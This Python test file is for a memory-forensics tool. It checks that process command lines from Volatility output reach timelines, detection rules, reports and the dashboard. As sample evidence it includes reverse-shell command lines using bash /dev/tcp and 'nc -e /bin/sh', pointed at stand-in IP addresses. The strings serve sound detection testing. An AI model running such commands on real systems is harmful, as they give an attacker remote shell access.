"""Tests for memory process cmdline capture, timeline propagation, rules, report, and dashboard."""

import json
from pathlib import Path
import shutil
import subprocess
import tempfile
import unittest

from forensix.case_config import load_case_config_from_file
from forensix.detection_engine import DetectionEngine
from forensix.memory_cli import load_memory_artifacts
from forensix.memory_models import (
    MemoryProcessArtifact,
    VolatilityExecutionRecord,
    VolatilityExecutionStatus,
)
from forensix.memory_process import extract_process_artifacts
from forensix.memory_rules import (
    RULE_NAME_MEMORY_CMDLINE_SHELL_NETWORK,
    create_memory_command_rules,
)
from forensix.memory_timeline import adapt_process_artifact
from forensix.pipeline_engine import EXIT_SUCCESS, run_pipeline
from forensix.volatility_adapter import VolatilityResult


class TestMemoryCommandCapture(unittest.TestCase):
    """Verify memory process cmdline extraction, detection, report, and dashboard display."""

    def setUp(self):
        self.repo_root = Path(__file__).resolve().parent.parent
        self.evidence_id = "MEM-11111111-2222-4333-8444-555555555555"
        self.exec_rec = VolatilityExecutionRecord(
            record_id="VOLEXEC-66666666-7777-8888-9999-000000000000",
            tool="volatility3",
            plugin="linux.pslist.PsList",
            sanitized_args=("linux.pslist.PsList",),
            status=VolatilityExecutionStatus.SUCCESS.value,
            executed=True,
            exit_code=0,
        )

    def test_cmdline_aliases_and_optional_handling(self):
        rows = (
            {"PID": 100, "COMM": "sshd", "CommandLine": "sshd: root@pts/0"},
            {"PID": 101, "COMM": "bash", "CmdLine": "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"},
            {"PID": 102, "COMM": "idle"},
        )
        res = VolatilityResult(execution_record=self.exec_rec, data=rows, raw_output="")
        out = extract_process_artifacts(res, self.evidence_id)

        self.assertEqual(out.valid_count, 3)
        self.assertEqual(out.rejected_count, 0)
        by_pid = {a.pid: a for a in out.artifacts}
        self.assertEqual(by_pid[100].cmdline, "sshd: root@pts/0")
        self.assertEqual(by_pid[101].cmdline, "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1")
        self.assertIsNone(by_pid[102].cmdline)
        self.assertEqual(by_pid[100].to_dict()["cmdline"], "sshd: root@pts/0")
        self.assertIsNone(by_pid[102].to_dict()["cmdline"])

    def test_conflicting_cmdline_aliases_rejected(self):
        rows = ({"PID": 200, "COMM": "nc", "CommandLine": "nc -l 4444", "cmdline": "nc -e /bin/sh"},)
        res = VolatilityResult(execution_record=self.exec_rec, data=rows, raw_output="")
        out = extract_process_artifacts(res, self.evidence_id)

        self.assertEqual(out.valid_count, 0)
        self.assertEqual(out.rejected_count, 1)
        self.assertEqual(out.rejections[0].reason_code, "CONFLICTING_ALIASES")
        self.assertEqual(out.rejections[0].field_name, "cmdline")

    def test_synthetic_json_load_timeline_and_rule_matching(self):
        mem_json = self.repo_root / "examples" / "case-synthetic" / "evidence_memory" / "memory_artifacts.json"
        artifacts, err = load_memory_artifacts(mem_json)
        self.assertIsNone(err)
        procs = {a.pid: a for a in artifacts if isinstance(a, MemoryProcessArtifact)}
        self.assertEqual(procs[1030].cmdline, "sshd: user_1002 [priv]")
        self.assertEqual(procs[1045].cmdline, "/bin/bash")
        self.assertEqual(procs[1050].cmdline, "nc -e /bin/sh 203.0.113.88 4444")

        timeline_events = []
        for proc in procs.values():
            for mte in adapt_process_artifact(proc):
                tev = mte.to_timeline_event()
                timeline_events.append(tev)

        by_pid_tev = {dict(ev.attributes)["pid"]: ev for ev in timeline_events}
        self.assertEqual(dict(by_pid_tev[1050].attributes)["cmdline"], "nc -e /bin/sh 203.0.113.88 4444")

        engine = DetectionEngine(create_memory_command_rules())
        dets = engine.evaluate(timeline_events)
        self.assertEqual(len(dets), 1)
        det = dets[0]
        self.assertEqual(det.rule_name, RULE_NAME_MEMORY_CMDLINE_SHELL_NETWORK)
        self.assertEqual(det.severity, "high")
        self.assertIn("command line", det.explanation.lower())
        self.assertNotIn("compromised", det.explanation.lower())

    def test_end_to_end_pipeline_report_and_dashboard_memory_cmdline(self):
        case_json = self.repo_root / "examples" / "case-synthetic" / "case.json"
        with tempfile.TemporaryDirectory() as tmp_dir:
            cfg = load_case_config_from_file(case_json)
            object.__setattr__(cfg, "output_dir", Path(tmp_dir) / "reports")
            res = run_pipeline(cfg)
            self.assertEqual(res.exit_code, EXIT_SUCCESS)

            json_path = next(p for p in res.output_files if p.name.startswith("report_") and p.suffix == ".json")
            html_path = next(p for p in res.output_files if p.name.startswith("report_") and p.suffix == ".html")
            raw_report = json.loads(json_path.read_text(encoding="utf-8"))
            details = raw_report["details"]

            mem_procs = details["memory_processes"]
            self.assertEqual(len(mem_procs), 3)
            self.assertEqual(
                {p["pid"]: p["cmdline"] for p in mem_procs},
                {
                    1030: "sshd: user_1002 [priv]",
                    1045: "/bin/bash",
                    1050: "nc -e /bin/sh 203.0.113.88 4444",
                },
            )

            cmdline_dets = [d for d in details["detections"] if d["rule_name"] == RULE_NAME_MEMORY_CMDLINE_SHELL_NETWORK]
            self.assertEqual(len(cmdline_dets), 1)
            self.assertEqual(cmdline_dets[0]["cmdline"], "nc -e /bin/sh 203.0.113.88 4444")
            self.assertEqual(cmdline_dets[0]["severity"], "high")

            html_text = html_path.read_text(encoding="utf-8")
            self.assertIn("Memory Processes", html_text)
            self.assertIn("sshd: user_1002 [priv]", html_text)
            self.assertIn("nc -e /bin/sh 203.0.113.88 4444", html_text)
            self.assertIn(RULE_NAME_MEMORY_CMDLINE_SHELL_NETWORK, html_text)

            node_bin = shutil.which("node")
            if node_bin:
                js_path = self.repo_root / "src" / "forensix" / "ui" / "dashboard.js"
                rep_summary = {
                    "id": raw_report["report_id"],
                    "report_type": "schema_8_0",
                    "counts": {
                        "artifact_count": raw_report["findings_summary"]["total_host_artifacts"],
                        "event_count": raw_report["findings_summary"]["total_timeline_events"],
                        "correlation_count": raw_report["findings_summary"]["total_correlations"],
                        "detection_count": raw_report["findings_summary"]["total_rule_evaluations"],
                        "matched_detection_count": raw_report["findings_summary"]["matched_detections"],
                        "audit_event_count": 0,
                    },
                }
                script = f"""
const fs = require('fs');
const vm = require('vm');
const jsCode = fs.readFileSync({json.dumps(str(js_path))}, 'utf8');
const elements = new Map();
function createMockElement(tag, id) {{
  const el = {{
    tagName: String(tag || 'div').toUpperCase(),
    id: id || '',
    children: [],
    className: '',
    textContent: '',
    classList: {{ add() {{}}, remove() {{}}, toggle() {{ return false; }} }},
    setAttribute() {{}},
    getAttribute() {{ return null; }},
    addEventListener() {{}},
    appendChild(child) {{ this.children.push(child); return child; }}
  }};
  if (id) elements.set(id, el);
  return el;
}}
function collectText(node) {{
  if (!node) return '';
  let out = node.textContent ? String(node.textContent) : '';
  if (Array.isArray(node.children)) out += ' ' + node.children.map(collectText).join(' ');
  return out;
}}
['summary-counts-grid', 'summary-detections-container', 'summary-memory-container'].forEach(id => createMockElement('div', id));
const sandbox = {{
  document: {{
    readyState: 'complete',
    getElementById(id) {{ if (!elements.has(id)) elements.set(id, createMockElement('div', id)); return elements.get(id); }},
    createElement: (tag) => createMockElement(tag),
    createTextNode: (t) => ({{ textContent: String(t) }}),
    querySelectorAll: () => []
  }},
  window: {{ location: {{ hash: '' }}, addEventListener() {{}} }},
  console,
  fetch: () => Promise.resolve({{ ok: true, json: () => Promise.resolve({{}}) }}),
  setTimeout: () => {{}},
  clearTimeout: () => {{}}
}};
const injected = jsCode.replace(
  'window.addEventListener("hashchange", handleHashRoute);',
  'window.__renderSummaryTab = renderSummaryTab; window.addEventListener("hashchange", handleHashRoute);'
);
vm.runInNewContext(injected, sandbox);
sandbox.window.__renderSummaryTab({json.dumps(rep_summary)}, {json.dumps(raw_report)});
console.log(JSON.stringify({{
  detText: collectText(elements.get('summary-detections-container')),
  memText: collectText(elements.get('summary-memory-container'))
}}));
"""
                proc = subprocess.run([node_bin, "-e", script], capture_output=True, text=True, check=True)
                out = json.loads(proc.stdout)
                self.assertIn(RULE_NAME_MEMORY_CMDLINE_SHELL_NETWORK, out["detText"])
                self.assertIn("nc -e /bin/sh 203.0.113.88 4444", out["detText"])
                self.assertIn("Observed Memory Processes", out["memText"])
                self.assertIn("sshd: user_1002 [priv]", out["memText"])
                self.assertIn("nc -e /bin/sh 203.0.113.88 4444", out["memText"])


if __name__ == "__main__":
    unittest.main()
